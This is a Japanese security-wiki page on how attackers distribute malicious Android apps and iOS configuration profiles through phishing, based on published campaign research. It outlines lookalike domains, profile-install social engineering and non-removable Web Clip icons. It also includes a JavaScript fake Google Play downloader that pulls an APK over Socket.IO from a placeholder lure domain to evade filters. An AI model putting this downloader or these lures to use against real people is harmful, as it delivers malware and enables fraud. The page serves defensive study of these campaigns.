# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>モバイルフィッシングと悪意のあるアプリの配布（Android・iOS）

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> このページでは、脅威アクターが**悪意あるAndroid APK**や**iOSモバイル構成プロファイル**を配布する手法として、フィッシング（SEO、ソーシャルエンジニアリング、偽ストア、出会い系アプリ、など）。
> 内容は、Zimperium zLabsが明らかにしたSarangTrapキャンペーン（2025年）およびその他の公開調査をもとにしています。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>攻撃の流れ

1. **SEO／フィッシングインフラ**
   * 見た目の似たドメインを数十個登録する（出会い系、クラウド共有、車のサービスなど）。  
     – Googleで上位表示されるよう、`<title>`要素に現地語のキーワードや絵文字を使う。  
     – Android（`.apk`）とiOSのインストール手順を、*両方とも*同じランディングページに掲載する。
2. **初期ダウンロード**
   * Android：*署名されていない* APK、または「サードパーティストア」のAPKへの直接リンク。  
   * iOS：`itms-services://`、または悪意のある**mobileconfig**プロファイルへの通常のHTTPSリンク（下記参照）。
3. **Androidのインストール後の挙動**
   * C2による実行制御、権限の悪用、ドロッパーの回避手法、バックグラウンドでの情報収集など、インストール後のマルウェアの挙動については、下記の専用ページ「Androidマルウェアの侵害後活動」で解説しています。
4. **iOSへの配信手法**
   * 1つの**モバイル構成プロファイル**で、`PayloadType=com.apple.sharedlicenses`、`com.apple.managedConfiguration`などを要求し、デバイスを「MDM」のような監視下に登録できます。  
   * ソーシャルエンジニアリングの手順：
     1. 「設定」➜ *プロファイルがダウンロード済み*を開く。
     2. *インストール*を3回タップする（フィッシングページにスクリーンショットを掲載）。  
     3. 署名されていないプロファイルを信頼する ➜ App Storeの審査を経ずに、攻撃者が*連絡先*と*写真*へのアクセス権を取得する。
5. **iOS Web Clipペイロード（フィッシングアプリのアイコン）**
   * `com.apple.webClip.managed`ペイロードを使うと、ブランドのアイコンやラベルを付けて、フィッシングURLを**ホーム画面に固定**できます。
   * Web Clipは**全画面表示**（ブラウザーのUIを非表示）にでき、**削除不可**に設定することもできます。その場合、アイコンを削除するには被害者がプロファイルを削除する必要があります。<sup>[[3]](#references)</sup>
6. **ネットワーク層**
   * 平文のHTTP。多くの場合、ポート80で、HOSTヘッダーは`api.<phishingdomain>.com`のような形式。
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)`（TLSなし → 簡単に発見可能）。

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Androidマルウェアの侵入後活動

C2、アクセシビリティの悪用、オーバーレイ、ATSによる自動化、DEXの段階的な読み込み、プレミアムSMS、永続化など、インストール後のAndroidマルウェアの手口については、次を参照してください:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Socket.IO/WebSocketを利用したAPKのすり替えと偽Google Playページ

攻撃者は、Google Playを装った誘導ページにSocket.IO/WebSocketチャネルを埋め込み、静的なAPKリンクを置き換える手口をますます利用しています。これにより、ペイロードのURLを隠し、URLや拡張子によるフィルターを回避し、実際のインストール画面らしい操作感を維持します。<sup>[[2]](#references)[[4]](#references)</sup>

実際の攻撃で確認された一般的なクライアントの処理の流れ:

<details>
<summary>Socket.IOを使った偽Playダウンローダー（JavaScript）</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

単純な対策を回避できる理由:
- 静的なAPKのURLは公開されず、WebSocketフレームからメモリ上でペイロードが再構成されます。
- 直接の.apkレスポンスをブロックするURL/MIME/拡張子フィルターでは、WebSocket/Socket.IO経由でトンネリングされたバイナリデータを見逃すことがあります。
- WebSocketを実行しないクローラーやURLサンドボックスは、ペイロードを取得できません。

WebSocketの手口とツールについては、こちらも参照してください:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ロマンスの暗黒面：SarangTrap恐喝キャンペーン](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Appleデバイス向けWeb Clipsのペイロード設定](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [インドネシアおよびベトナムのAndroidユーザーを標的とするバンキング型トロイの木馬](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
